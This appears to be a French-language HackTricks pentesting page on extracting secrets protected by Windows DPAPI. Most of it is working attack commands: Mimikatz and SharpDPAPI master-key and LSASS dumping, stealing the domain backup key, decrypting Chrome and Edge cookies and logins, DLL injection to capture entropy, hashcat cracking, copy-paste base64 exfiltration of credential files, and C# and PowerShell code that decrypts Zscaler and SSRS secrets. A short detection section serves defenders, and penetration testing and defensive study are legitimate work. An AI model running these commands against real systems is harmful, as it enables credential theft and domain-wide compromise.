# <span class="translation-source-anchor" id="dpapi---extracting-passwords"></span>DPAPI - Extraction des mots de passe

{{#include ../../banners/hacktricks-training.md}}



## <span class="translation-source-anchor" id="what-is-dpapi"></span>Qu’est-ce que DPAPI ?

L’API de protection des données (DPAPI) est principalement utilisée dans le système d’exploitation Windows pour le **chiffrement symétrique de clés privées asymétriques**, en s’appuyant sur des secrets utilisateur ou système comme source importante d’entropie. Cette approche simplifie le chiffrement pour les développeurs en leur permettant de chiffrer des données à l’aide d’une clé dérivée des secrets d’ouverture de session de l’utilisateur ou, pour le chiffrement système, des secrets d’authentification du domaine du système, ce qui évite aux développeurs de devoir gérer eux-mêmes la protection de la clé de chiffrement.

La façon la plus courante d’utiliser DPAPI consiste à recourir aux fonctions **`CryptProtectData` et `CryptUnprotectData`** , qui permettent aux applications de chiffrer et de déchiffrer des données dans le contexte de sécurité du processus actuellement connecté. Par défaut, seul le même utilisateur ou le même contexte système que celui qui les a chiffrées peut déchiffrer les données.<sup>[[2]](#references)[[3]](#references)</sup>

Ces fonctions acceptent également un **paramètre d’entropie** facultatif utilisé pendant le chiffrement et le déchiffrement. Les données protégées à l’aide d’une entropie facultative nécessitent cette même valeur d’entropie pour être déchiffrées.<sup>[[2]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="users-key-generation"></span>Génération des clés utilisateur

DPAPI dérive une valeur propre à l’utilisateur (souvent appelée **préclé**) à partir des identifiants de l’utilisateur. La méthode de dérivation exacte dépend du compte et de la version du système d’exploitation. Par exemple, Impacket essaie une méthode HMAC-SHA1 basée sur l’empreinte SHA-1 du mot de passe en UTF-16LE, une autre basée sur le hachage MD4/NT du mot de passe, ainsi qu’une méthode dérivée de PBKDF2-SHA256 pour les utilisateurs protégés. C’est pourquoi les outils hors ligne peuvent souvent dériver les éléments nécessaires à partir du mot de passe en clair ou d’un hachage NT disponible.<sup>[[2]](#references)[[10]](#references)</sup>

C’est particulièrement intéressant, car si un attaquant parvient à obtenir le hachage du mot de passe de l’utilisateur, il peut :

- **Déchiffrer toutes les données chiffrées à l’aide de DPAPI** avec la clé de cet utilisateur, sans avoir à contacter d’API
- Essayer de **casser le mot de passe** hors ligne afin de générer la clé DPAPI valide

DPAPI conserve une ou plusieurs **clés principales** pour chaque utilisateur, au lieu de créer une nouvelle clé principale pour chaque bloc protégé. Chaque clé principale possède un **GUID** (identifiant global unique), et un bloc chiffré indique la clé principale qui le protège.<sup>[[2]](#references)</sup>

Les clés principales sont stockées dans le répertoire **`%APPDATA%\Microsoft\Protect\<sid>\<guid>`** , où `{SID}` correspond à l’identifiant de sécurité de l’utilisateur. Le fichier de clé principale contient des éléments protégés par la **préclé** de l’utilisateur et, pour les utilisateurs du domaine, des éléments de récupération protégés par une **clé de sauvegarde du domaine**.<sup>[[2]](#references)</sup>

Notez que **la clé de domaine utilisée pour chiffrer la clé principale se trouve sur les contrôleurs de domaine et ne change jamais**. Ainsi, si un attaquant a accès au contrôleur de domaine, il peut récupérer la clé de sauvegarde du domaine et déchiffrer les clés principales de tous les utilisateurs du domaine.<sup>[[2]](#references)</sup>

Les en-têtes des blocs chiffrés contiennent le **GUID de la clé principale** qui a servi à chiffrer les données.

> [!TIP]
> Les blocs chiffrés DPAPI commencent par **`01 00 00 00`**

Trouver les clés principales :

```bash
Get-ChildItem C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem C:\Users\USER\AppData\Local\Microsoft\Protect
Get-ChildItem -Hidden C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\USER\AppData\Local\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\USER\AppData\Roaming\Microsoft\Protect\{SID}
Get-ChildItem -Hidden C:\Users\USER\AppData\Local\Microsoft\Protect\{SID}
```

Voici à quoi ressemble un ensemble de clés principales d’un utilisateur :

![Qu’est-ce que DPAPI – génération des clés utilisateur : voici à quoi ressemble un ensemble de clés principales d’un utilisateur](<../../images/image (1121).png>)

### <span class="translation-source-anchor" id="machinesystem-key-generation"></span>Génération des clés machine/système

Cette clé est utilisée par la machine pour chiffrer des données. Elle repose sur le **secret LSA DPAPI_SYSTEM**, une clé spéciale à laquelle seul l’utilisateur SYSTEM peut accéder. Cette clé sert à chiffrer les données auxquelles le système lui-même doit pouvoir accéder, comme les identifiants propres à la machine ou les secrets à l’échelle du système.<sup>[[2]](#references)</sup>

Notez que ces clés **ne disposent pas de sauvegarde de domaine** et ne sont donc accessibles que localement :

- **Mimikatz** peut y accéder en extrayant les secrets LSA à l’aide de la commande : `mimikatz lsadump::secrets`
- Le secret est stocké dans le registre. Un administrateur pourrait donc **modifier les autorisations DACL pour y accéder**. Le chemin du registre est : `HKEY_LOCAL_MACHINE\SECURITY\Policy\Secrets\DPAPI_SYSTEM`
- L’extraction hors ligne à partir des ruches du registre est également possible. Par exemple, en tant qu’administrateur sur la cible, enregistrez les ruches et exfiltrez-les :

```cmd
reg save HKLM\SYSTEM C:\Windows\Temp\system.hiv
reg save HKLM\SECURITY C:\Windows\Temp\security.hiv
```

Sur votre machine d’analyse, récupérez ensuite le secret LSA DPAPI_SYSTEM à partir des ruches et utilisez-le pour déchiffrer les blobs DPAPI à portée machine (par exemple, les identifiants d’applications protégés par la machine ou les profils Wi-Fi) :

```text
mimikatz lsadump::secrets /system:C:\path\system.hiv /security:C:\path\security.hiv
# Look for the DPAPI_SYSTEM secret in the output
```

Exemple propre à Veeam concernant DPAPI :

{{#ref}}
../../network-services-pentesting/pentesting-veeam-backup-and-replication.md
{{#endref}}

### <span class="translation-source-anchor" id="protected-data-by-dpapi"></span>Données protégées par DPAPI

Parmi les données personnelles protégées par DPAPI figurent :

- Identifiants Windows
- Les mots de passe et les données de saisie automatique d’Internet Explorer et de Google Chrome
- Les mots de passe des comptes de messagerie et FTP internes pour des applications comme Outlook et Windows Mail
- Les mots de passe des dossiers partagés, des ressources, des réseaux sans fil et du coffre-fort Windows, y compris les clés de chiffrement
- Les mots de passe des connexions Bureau à distance, de .NET Passport et les clés privées utilisées à diverses fins de chiffrement et d’authentification
- Les mots de passe réseau gérés par le Gestionnaire d’identifiants et les données personnelles des applications utilisant CryptProtectData, comme Skype, MSN Messenger, etc.
- Blobs chiffrés dans le registre
- ...

Les données protégées par le système comprennent :
- Mots de passe Wi-Fi
- ...

Les mots de passe des tâches planifiées relèvent d’une question distincte concernant les secrets LSA. Une tâche enregistrée avec le [type d’ouverture de session « Mot de passe »](https://learn.microsoft.com/en-us/windows/win32/api/taskschd/ne-taskschd-task_logon_type) peut stocker un mot de passe permettant une récupération avec un compte Administrateur local/SYSTEM ; une tâche S4U ou utilisant un jeton interactif ne prouve pas qu’un mot de passe a été enregistré. Le principal d’une tâche et son type d’ouverture de session sont des indicateurs plus fiables que le seul nom du compte d’exécution.

### <span class="translation-source-anchor" id="master-key-extraction-options"></span>Options d’extraction des clés maîtresses

- Si l’utilisateur dispose de privilèges d’administrateur de domaine, il peut accéder à la **clé de sauvegarde du domaine** pour déchiffrer toutes les clés maîtresses des utilisateurs du domaine :

```bash
# Mimikatz
lsadump::backupkeys /system:<DOMAIN CONTROLLER> /export

# SharpDPAPI
SharpDPAPI.exe backupkey [/server:SERVER.domain] [/file:key.pvk]
```

- Avec des privilèges d’administrateur local, il est possible d’**accéder à la mémoire LSASS** pour extraire les clés maîtresses DPAPI de tous les utilisateurs connectés et la clé SYSTEM.

```bash
# Mimikatz
mimikatz sekurlsa::dpapi
```

- Si l’utilisateur dispose de privilèges d’administrateur local, il peut accéder au **secret LSA DPAPI_SYSTEM** pour déchiffrer les clés maîtresses de la machine :

```bash
# Mimikatz
lsadump::secrets /system:DPAPI_SYSTEM /export
```

- Si le mot de passe ou le hachage NTLM de l’utilisateur est connu, vous pouvez **déchiffrer directement les clés maîtresses de l’utilisateur** :

```bash
# Mimikatz
dpapi::masterkey /in:<C:\PATH\MASTERKEY_LOCATON> /sid:<USER_SID> /password:<USER_PLAINTEXT> /protected

# SharpDPAPI
SharpDPAPI.exe masterkeys /password:PASSWORD
```

- Si vous êtes connecté à une session en tant qu’utilisateur, il est possible de demander au contrôleur de domaine la **clé de sauvegarde pour déchiffrer les clés maîtresses via RPC**. Si vous êtes administrateur local et que l’utilisateur est connecté, vous pouvez **voler son jeton de session** à cette fin :

```bash
# Mimikatz
dpapi::masterkey /in:"C:\Users\USER\AppData\Roaming\Microsoft\Protect\SID\GUID" /rpc

# SharpDPAPI
SharpDPAPI.exe masterkeys /rpc
```


## <span class="translation-source-anchor" id="list-vault"></span>Lister les coffres

```bash
# From cmd
vaultcmd /listcreds:"Windows Credentials" /all

# From mimikatz
mimikatz vault::list
```

## <span class="translation-source-anchor" id="access-dpapi-encrypted-data"></span>Accéder aux données chiffrées par DPAPI

### <span class="translation-source-anchor" id="find-dpapi-encrypted-data"></span>Rechercher les données chiffrées par DPAPI

Les **fichiers protégés** des utilisateurs courants se trouvent dans :

- `C:\Users\username\AppData\Roaming\Microsoft\Protect\*`
- `C:\Users\username\AppData\Roaming\Microsoft\Credentials\*`
- `C:\Users\username\AppData\Roaming\Microsoft\Vault\*`
- Pensez également à remplacer `\Roaming\` par `\Local\` dans les chemins ci-dessus.

Exemples d’énumération :

```bash
dir /a:h C:\Users\username\AppData\Local\Microsoft\Credentials\
dir /a:h C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

[**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI) peut rechercher des blobs chiffrés par DPAPI dans le système de fichiers, le registre et les blobs B64 :<sup>[[12]](#references)</sup>

```bash
# Search blobs in the registry
search /type:registry [/path:HKLM] # Search complete registry by default

# Search blobs in folders
search /type:folder /path:C:\path\to\folder
search /type:folder /path:C:\Users\username\AppData\

# Search a blob inside a file
search /type:file /path:C:\path\to\file

# Search a blob inside B64 encoded data
search /type:base64 [/base:<base64 string>]
```

Notez que [**SharpChrome**](https://github.com/GhostPack/SharpDPAPI) (du même dépôt) peut être utilisé pour déchiffrer des données sensibles protégées par DPAPI, comme les cookies.<sup>[[12]](#references)</sup>

#### <span class="translation-source-anchor" id="chromiumedgeelectron-quick-recipes-sharpchrome"></span>Recettes rapides pour Chromium/Edge/Electron (SharpChrome)

- Utilisateur actuel, déchiffrement interactif des identifiants/cookies enregistrés (fonctionne même avec les cookies Chrome 127+ liés à l’application, car la clé supplémentaire est récupérée dans le Gestionnaire d’informations d’identification de l’utilisateur lors de l’exécution dans le contexte de cet utilisateur) :

```cmd
SharpChrome logins  /browser:edge  /unprotect
SharpChrome cookies /browser:chrome /format:csv /unprotect
```

- Analyse hors ligne lorsque vous ne disposez que des fichiers. Extrayez d’abord la clé d’état AES du fichier « Local State » du profil, puis utilisez-la pour déchiffrer la base de données des cookies :

```cmd
# Dump the AES state key from Local State (DPAPI will be used if running as the user)
SharpChrome statekeys /target:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Local State" /unprotect
# Copy the hex state key value (e.g., "48F5...AB") and pass it to cookies
SharpChrome cookies /target:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Default\Cookies" /statekey:48F5...AB /format:json
```

- Triage à l’échelle du domaine/à distance lorsque vous disposez de la clé de sauvegarde DPAPI du domaine (PVK) et des droits d’administrateur sur l’hôte cible :

```cmd
SharpChrome cookies /server:HOST01 /browser:edge /pvk:BASE64
SharpChrome logins  /server:HOST01 /browser:chrome /pvk:key.pvk
```

- Si vous disposez de la préclé/clé d’identification DPAPI d’un utilisateur (provenant de LSASS), vous pouvez ignorer le cassage du mot de passe et déchiffrer directement les données du profil :

```cmd
# For SharpChrome use /prekey; for SharpDPAPI use /credkey
SharpChrome cookies /browser:edge /prekey:SHA1_HEX
SharpDPAPI.exe credentials /credkey:SHA1_HEX
```

Remarques
- Les versions récentes de Chrome/Edge peuvent stocker certains cookies à l’aide du chiffrement « App-Bound ». Le déchiffrement hors ligne de ces cookies spécifiques est impossible sans la clé App-Bound supplémentaire ; exécutez SharpChrome dans le contexte de l’utilisateur cible pour la récupérer automatiquement. Voir l’article de blog sur la sécurité de Chrome cité ci-dessous.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="access-keys-and-data"></span>Accéder aux clés et aux données

- **Utilisez SharpDPAPI** pour récupérer les identifiants à partir des fichiers chiffrés avec DPAPI de la session en cours :

```bash
# Decrypt user data
## Note that 'triage' is like running credentials, vaults, rdg and certificates
SharpDPAPI.exe [credentials|vaults|rdg|keepass|certificates|triage] /unprotect

# Decrypt machine data
SharpDPAPI.exe machinetriage 
```

- **Obtenir les informations sur les identifiants** , comme les données chiffrées et le guidMasterKey.<sup>[[3]](#references)</sup>

```bash
mimikatz dpapi::cred /in:C:\Users\<username>\AppData\Local\Microsoft\Credentials\28350839752B38B238E5D56FDD7891A7

[...]
guidMasterKey      : {3e90dd9e-f901-40a1-b691-84d7f647b8fe}
[...]
pbData             : b8f619[...snip...]b493fe
[..]
```

- **Accéder aux clés principales** :

Déchiffrez la clé principale d’un utilisateur en demandant la **clé de sauvegarde du domaine** via RPC :
```bash
# Mimikatz
dpapi::masterkey /in:"C:\Users\USER\AppData\Roaming\Microsoft\Protect\SID\GUID" /rpc

# SharpDPAPI
SharpDPAPI.exe masterkeys /rpc
```

L’outil **SharpDPAPI** prend également en charge les arguments suivants pour le déchiffrement des clés principales (notez qu’il est possible d’utiliser `/rpc` pour récupérer la clé de sauvegarde du domaine, `/password` pour utiliser un mot de passe en clair, ou `/pvk` pour spécifier un fichier de clé privée de domaine DPAPI…) :<sup>[[12]](#references)</sup>

```
/target:FILE/folder     -   triage a specific masterkey, or a folder full of masterkeys (otherwise triage local masterkeys)
/pvk:BASE64...          -   use a base64'ed DPAPI domain private key file to first decrypt reachable user masterkeys
/pvk:key.pvk            -   use a DPAPI domain private key file to first decrypt reachable user masterkeys
/password:X             -   decrypt the target user's masterkeys using a plaintext password (works remotely)
/ntlm:X                 -   decrypt the target user's masterkeys using a NTLM hash (works remotely)
/credkey:X              -   decrypt the target user's masterkeys using a DPAPI credkey (domain or local SHA1, works remotely)
/rpc                    -   decrypt the target user's masterkeys by asking domain controller to do so
/server:SERVER          -   triage a remote server, assuming admin access
/hashes                 -   output usermasterkey file 'hashes' in JTR/Hashcat format (no decryption)
```

- **Déchiffrer des données à l’aide d’une clé principale** :

```bash
# Mimikatz
dpapi::cred /in:C:\path\to\encrypted\file /masterkey:<MASTERKEY>

# SharpDPAPI
SharpDPAPI.exe /target:<FILE/folder> /ntlm:<NTLM_HASH>
```

L’outil **SharpDPAPI** prend également en charge les arguments suivants pour le déchiffrement de `credentials|vaults|rdg|keepass|triage|blob|ps` (notez qu’il est possible d’utiliser `/rpc` pour récupérer la clé de sauvegarde du domaine, `/password` pour utiliser un mot de passe en clair, `/pvk` pour spécifier un fichier de clé privée de domaine DPAPI, `/unprotect` pour utiliser la session de l’utilisateur actuel…) :<sup>[[12]](#references)</sup>

```
Decryption:
/unprotect          -   force use of CryptUnprotectData() for 'ps', 'rdg', or 'blob' commands
/pvk:BASE64...      -   use a base64'ed DPAPI domain private key file to first decrypt reachable user masterkeys
/pvk:key.pvk        -   use a DPAPI domain private key file to first decrypt reachable user masterkeys
/password:X         -   decrypt the target user's masterkeys using a plaintext password (works remotely)
/ntlm:X             -   decrypt the target user's masterkeys using a NTLM hash (works remotely)
/credkey:X          -   decrypt the target user's masterkeys using a DPAPI credkey (domain or local SHA1, works remotely)
/rpc                -   decrypt the target user's masterkeys by asking domain controller to do so
GUID1:SHA1 ...      -   use a one or more GUID:SHA1 masterkeys for decryption
/mkfile:FILE        -   use a file of one or more GUID:SHA1 masterkeys for decryption

Targeting:
/target:FILE/folder -   triage a specific 'Credentials','.rdg|RDCMan.settings', 'blob', or 'ps' file location, or 'Vault' folder
/server:SERVER      -   triage a remote server, assuming admin access
                        Note: must use with /pvk:KEY or /password:X
                        Note: not applicable to 'blob' or 'ps' commands
```

- Utiliser directement une préclé/credkey DPAPI (aucun mot de passe requis)

Si vous pouvez vider LSASS, Mimikatz expose souvent une clé DPAPI propre à chaque ouverture de session, qui peut servir à déchiffrer les clés principales de l’utilisateur sans connaître le mot de passe en clair. Transmettez directement cette valeur à l’outil :

```cmd
# SharpDPAPI accepts the "credkey" (domain or local SHA1)
SharpDPAPI.exe triage /credkey:SHA1_HEX

# SharpChrome accepts the same value as a "prekey"
SharpChrome logins /browser:edge /prekey:SHA1_HEX
```


- Déchiffrer des données à l’aide de la **session de l’utilisateur actuel** :

```bash
# Mimikatz
dpapi::blob /in:C:\path\to\encrypted\file /unprotect

# SharpDPAPI
SharpDPAPI.exe blob /target:C:\path\to\encrypted\file /unprotect
```

---

### <span class="translation-source-anchor" id="offline-decryption-with-impacket-dpapipy"></span>Déchiffrement hors ligne avec dpapi.py d’Impacket

Si vous disposez du SID et du mot de passe (ou du hachage NT) de l’utilisateur victime, vous pouvez déchiffrer entièrement hors ligne les clés principales DPAPI et les blobs du Gestionnaire d’identifiants à l’aide de dpapi.py d’Impacket.<sup>[[10]](#references)[[11]](#references)</sup>

- Identifier les artefacts sur le disque :
  - Blob(s) du Gestionnaire d’identifiants : %APPDATA%\Microsoft\Credentials\<hex>
  - Clé principale correspondante : %APPDATA%\Microsoft\Protect\<SID>\{GUID}

- Si les outils de transfert de fichiers sont peu fiables, encodez les fichiers en base64 sur la machine et copiez le résultat :

```powershell
# Base64-encode files for copy/paste exfil
[Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:APPDATA\Microsoft\Credentials\C8D69E...B9"))
[Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:APPDATA\Microsoft\Protect\<SID>\556a2412-1275-4ccf-b721-e6a0b4f90407"))
```

- Déchiffrez la clé principale avec le SID et le mot de passe/hachage de l’utilisateur :

```bash
# Plaintext password
python3 dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 \
  -sid S-1-5-21-1111-2222-3333-1107 -password 'UserPassword!'

# Or with NT hash
python3 dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 \
  -sid S-1-5-21-1111-2222-3333-1107 -key 0x<NTLM_HEX>
```

- Utilisez la clé principale déchiffrée pour déchiffrer le blob d’identifiants :

```bash
python3 dpapi.py credential -file C8D69EBE9A43E9DEBF6B5FBD48B521B9 -key 0x<MASTERKEY_HEX>
# Expect output like: Type=CRED_TYPE_DOMAIN_PASSWORD; Target=Domain:target=DOMAIN
# Username=<user> ; Password=<cleartext>
```

Ce processus permet souvent de récupérer les identifiants de domaine enregistrés par des applications utilisant le Gestionnaire d’identifiants Windows, y compris des comptes administratifs (p. ex. `*_adm`).

---

### <span class="translation-source-anchor" id="handling-optional-entropy-third-party-entropy"></span>Gestion de l’entropie facultative (« entropie tierce »)

Certaines applications transmettent une valeur d’**entropie** supplémentaire à `CryptProtectData`. Sans cette valeur, le blob ne peut pas être déchiffré, même si la clé principale correcte est connue. Il est donc essentiel d’obtenir l’entropie pour cibler les identifiants protégés de cette manière (p. ex. Microsoft Outlook et certains clients VPN).

[**EntropyCapture**](https://github.com/SpecterOps/EntropyCapture) (2022) est une DLL en mode utilisateur qui intercepte les fonctions DPAPI dans le processus cible et enregistre de manière transparente toute entropie facultative fournie. L’exécution d’EntropyCapture en mode **injection de DLL** sur des processus tels que `outlook.exe` ou `vpnclient.exe` génère un fichier associant chaque tampon d’entropie au processus appelant et au blob. L’entropie capturée peut ensuite être fournie à **SharpDPAPI** (`/entropy:`) ou à **Mimikatz** (`/entropy:<file>`) afin de déchiffrer les données.<sup>[[6]](#references)</sup>

```powershell
# Inject EntropyCapture into the current user's Outlook
InjectDLL.exe -pid (Get-Process outlook).Id -dll EntropyCapture.dll

# Later decrypt a credential blob that required entropy
SharpDPAPI.exe blob /target:secret.cred /entropy:entropy.bin /ntlm:<hash>
```


### <span class="translation-source-anchor" id="cracking-masterkeys-offline-hashcat--dpapisnoop"></span>Casser les masterkeys hors ligne (Hashcat et DPAPISnoop)

Microsoft a introduit un format de masterkey **context 3** à partir de Windows 10 v1607 (2016). `hashcat` v6.2.6 (décembre 2023) a ajouté les modes de hachage **22100** (masterkey DPAPI v1 context ), **22101** (context 1) et **22102** (context 3), permettant de casser les mots de passe utilisateur par GPU directement à partir du fichier masterkey. Les attaquants peuvent donc mener des attaques par dictionnaire ou par force brute sans interagir avec le système cible.<sup>[[7]](#references)</sup>

`DPAPISnoop` (2024) automatise le processus :

```bash
# Parse a whole Protect folder, generate hashcat format and crack
DPAPISnoop.exe masterkey-parse C:\Users\bob\AppData\Roaming\Microsoft\Protect\<sid> --mode hashcat --outfile bob.hc
hashcat -m 22102 bob.hc wordlist.txt -O -w4
```

L’outil peut également analyser les blobs Credential et Vault, les déchiffrer à l’aide des clés cassées et exporter les mots de passe en clair.<sup>[[8]](#references)</sup>


### <span class="translation-source-anchor" id="access-other-machine-data"></span>Accéder aux données d’autres machines

Dans **SharpDPAPI et SharpChrome** , vous pouvez indiquer l’option **`/server:HOST`** pour accéder aux données d’une machine distante. Bien sûr, vous devez pouvoir accéder à cette machine ; dans l’exemple suivant, on suppose que la **clé de chiffrement de sauvegarde du domaine est connue** :

```bash
SharpDPAPI.exe triage /server:HOST /pvk:BASE64
SharpChrome cookies /server:HOST /pvk:BASE64
```

### <span class="translation-source-anchor" id="ssrs-report-server-database-connection"></span>Connexion à la base de données du serveur de rapports SSRS

Sur un hôte SQL Server Reporting Services (SSRS), le fichier `RSReportServer.config` peut contenir un `<Dsn>` chiffré destiné à la base de données du serveur de rapports.<sup>[[15]](#references)</sup> SSRS protège ces paramètres de connexion à l’aide d’une **clé locale au niveau de la machine** ; les identifiants des sources de données externes des rapports sont plutôt chiffrés dans la base de données du serveur de rapports à l’aide de sa clé symétrique.<sup>[[14]](#references)</sup>

Dans le cas rapporté, l’attaquant a extrait le `Dsn` et a tenté de déchiffrer ses octets décodés depuis Base64 avec `ProtectedData.Unprotect` et la portée `LocalMachine`.<sup>[[13]](#references)</sup>

Avec un accès en lecture au fichier de configuration SSRS sur la machine qui l’a protégé, repérez le chemin réel de l’instance et examinez la valeur. Le chemin d’exemple correspond à SSRS 2017 et aux versions ultérieures ; la protection au niveau de la machine ne nécessite pas le contexte du compte de service SSRS.<sup>[[14]](#references)[[15]](#references)</sup>

```powershell
$path = 'C:\Program Files\Microsoft SQL Server Reporting Services\SSRS\ReportServer\rsreportserver.config'
$config = Get-Content $path -Raw
$b64 = [regex]::Match($config, '<Dsn>([^<]+)</Dsn>').Groups[1].Value
$blob = [Convert]::FromBase64String($b64)
$plain = [Security.Cryptography.ProtectedData]::Unprotect($blob, $null, 'LocalMachine')
[Text.Encoding]::UTF8.GetString($plain)
```

Un `Dsn` vide ou absent ne fournit rien à déchiffrer à cette méthode.<sup>[[15]](#references)</sup> Une chaîne de connexion déchiffrée ne contient **pas** nécessairement un mot de passe réutilisable : SSRS peut utiliser son compte de service, ou un compte de domaine configuré peut avoir des paramètres distincts `LogonUser`, `LogonDomain` et `LogonCred`.<sup>[[15]](#references)</sup> Copier uniquement la valeur chiffrée sur une autre machine ne lui donne pas la clé de protection de l’hôte d’origine.<sup>[[14]](#references)</sup>

Pour d’autres méthodes d’accès à SQL Server, consultez [Tests d’intrusion MSSQL](../../network-services-pentesting/pentesting-mssql-microsoft-sql-server/).

## <span class="translation-source-anchor" id="other-tools"></span>Autres outils

### HEKATOMB

[**HEKATOMB**](https://github.com/Processus-Thief/HEKATOMB) est un outil qui automatise l’extraction de tous les utilisateurs et ordinateurs de l’annuaire LDAP, ainsi que l’extraction de la clé de sauvegarde du contrôleur de domaine via RPC. Le script résout ensuite l’adresse IP de chaque ordinateur, puis utilise smbclient sur chacun d’eux pour récupérer tous les blobs DPAPI de tous les utilisateurs et tout déchiffrer à l’aide de la clé de sauvegarde du domaine.

`python3 hekatomb.py -hashes :ed0052e5a66b1c8e942cc9481a50d56 DOMAIN.local/administrator@10.0.0.1 -debug -dnstcp`

La liste des ordinateurs extraite de LDAP vous permet de trouver chaque sous-réseau, même si vous ne les connaissiez pas !

### DonPAPI 2.x (2024-05)

[**DonPAPI**](https://github.com/login-securite/DonPAPI) peut automatiquement extraire les secrets protégés par DPAPI. La version 2.x a introduit :<sup>[[9]](#references)</sup>

* Collecte parallèle de blobs depuis des centaines d’hôtes
* Analyse des clés principales **context 3** et intégration du cassage automatique avec Hashcat
* Prise en charge des cookies chiffrés « App-Bound » de Chrome (voir la section suivante)
* Un nouveau mode **`--snapshot`** pour interroger régulièrement les points de terminaison et comparer les nouveaux blobs créés 

### DPAPISnoop

[**DPAPISnoop**](https://github.com/Leftp/DPAPISnoop) est un analyseur C# de fichiers de clés principales, d’informations d’identification et de coffres, qui peut générer des formats Hashcat/JtR et, en option, lancer automatiquement le cassage. Il prend entièrement en charge les formats de clés principales machine et utilisateur jusqu’à Windows 11 24H1.<sup>[[8]](#references)</sup>


## <span class="translation-source-anchor" id="common-detections"></span>Détections courantes

- Accès aux fichiers dans `C:\Users\*\AppData\Roaming\Microsoft\Protect\*`, `C:\Users\*\AppData\Roaming\Microsoft\Credentials\*` et d’autres répertoires liés à DPAPI.
    - En particulier depuis un partage réseau tel que **C$** ou **ADMIN$**.
- Utilisation de **Mimikatz**, de **SharpDPAPI** ou d’outils similaires pour accéder à la mémoire de LSASS ou extraire les clés principales.
- Événement **4662** : *Une opération a été effectuée sur un objet* – peut être corrélé à l’accès à l’objet **`BCKUPKEY`** .
- Événement **4673/4674** lorsqu’un processus demande *SeTrustedCredManAccessPrivilege* (Gestionnaire d’informations d’identification)

---
### <span class="translation-source-anchor" id="2023-2025-vulnerabilities--ecosystem-changes"></span>Vulnérabilités et changements de l’écosystème de 2023 à 2025

* **CVE-2023-36004 – Usurpation du canal sécurisé DPAPI de Windows** (novembre 2023). Un attaquant ayant accès au réseau pouvait tromper un membre du domaine pour qu’il récupère une clé de sauvegarde DPAPI malveillante, permettant ainsi de déchiffrer les clés principales des utilisateurs. Corrigée dans la mise à jour cumulative de novembre 2023 – les administrateurs doivent s’assurer que les contrôleurs de domaine et les postes de travail sont entièrement à jour.<sup>[[4]](#references)</sup>
* **Chiffrement des cookies « App-Bound » de Chrome 127** (juillet 2024) : la protection historique reposant uniquement sur DPAPI a été remplacée par une clé supplémentaire stockée dans le **Gestionnaire d’informations d’identification** de l’utilisateur. Le déchiffrement hors ligne des cookies nécessite désormais à la fois la clé principale DPAPI et la **clé App-Bound enveloppée avec GCM**. SharpChrome v2.3 et DonPAPI 2.x peuvent récupérer la clé supplémentaire lorsqu’ils sont exécutés dans le contexte de l’utilisateur.<sup>[[5]](#references)</sup>


### <span class="translation-source-anchor" id="case-study-zscaler-client-connector--custom-entropy-derived-from-sid"></span>Étude de cas : Zscaler Client Connector – entropie personnalisée dérivée du SID

Zscaler Client Connector stocke plusieurs fichiers de configuration sous `C:\ProgramData\Zscaler` (par ex. `config.dat`, `users.dat`, `*.ztc`, `*.mtt`, `*.mtc`, `*.mtp`).  Chaque fichier est chiffré avec **DPAPI (portée machine)** , mais l’éditeur fournit une **entropie personnalisée** qui est *calculée au moment de l’exécution* au lieu d’être stockée sur le disque.<sup>[[1]](#references)</sup>

L’entropie est reconstruite à partir de deux éléments :

1. Un secret codé en dur intégré dans `ZSACredentialProvider.dll`.
2. Le **SID** du compte Windows auquel appartient la configuration.

L’algorithme implémenté par la DLL est équivalent à :

```csharp
byte[] secret = Encoding.UTF8.GetBytes(HARDCODED_SECRET);
byte[] sid    = Encoding.UTF8.GetBytes(CurrentUserSID);

// XOR the two buffers byte-by-byte
byte[] tmp = new byte[secret.Length];
for (int i = 0; i < secret.Length; i++)
    tmp[i] = (byte)(sid[i] ^ secret[i]);

// Split in half and XOR both halves together to create the final entropy buffer
byte[] entropy = new byte[tmp.Length / 2];
for (int i = 0; i < entropy.Length; i++)
    entropy[i] = (byte)(tmp[i] ^ tmp[i + entropy.Length]);
```

Comme le secret est intégré à une DLL lisible depuis le disque, **tout attaquant local disposant des droits SYSTEM peut régénérer l’entropie pour n’importe quel SID** et déchiffrer les blobs hors ligne :

```csharp
byte[] blob = File.ReadAllBytes(@"C:\ProgramData\Zscaler\<SID>++config.dat");
byte[] clear = ProtectedData.Unprotect(blob, RebuildEntropy(secret, sid), DataProtectionScope.LocalMachine);
Console.WriteLine(Encoding.UTF8.GetString(clear));
```

Le déchiffrement révèle l’intégralité de la configuration JSON, y compris chaque **contrôle de posture de l’appareil** et sa valeur attendue – des informations très précieuses pour tenter des contournements côté client.

> CONSEIL : les autres artefacts chiffrés (`*.mtt`, `*.mtp`, `*.mtc`, `*.ztc`) sont protégés par DPAPI **sans** entropie (`16` octets nuls). Ils peuvent donc être déchiffrés directement avec `ProtectedData.Unprotect` une fois les privilèges SYSTEM obtenus.

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Synacktiv – Faut-il faire confiance à votre confiance zéro ? Contournement des contrôles de posture de Zscaler](https://www.synacktiv.com/en/publications/should-you-trust-your-zero-trust-bypassing-zscaler-posture-checks.html)
- [2] [Secrets DPAPI. Analyse de sécurité et récupération de données dans DPAPI](https://www.passcape.com/index.php?section=docsys&cmd=details&id=28#13)
- [3] [Lecture des secrets chiffrés par DPAPI avec Mimikatz et C++](https://www.ired.team/offensive-security/credential-access-and-credential-dumping/reading-dpapi-encrypted-secrets-with-mimikatz-and-c++#using-dpapis-to-encrypt-decrypt-data-in-c)
- [4] [CVE-2023-36004 - Vulnérabilité d’usurpation de Windows DPAPI (Data Protection Application Programming Interface)](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2023-36004)
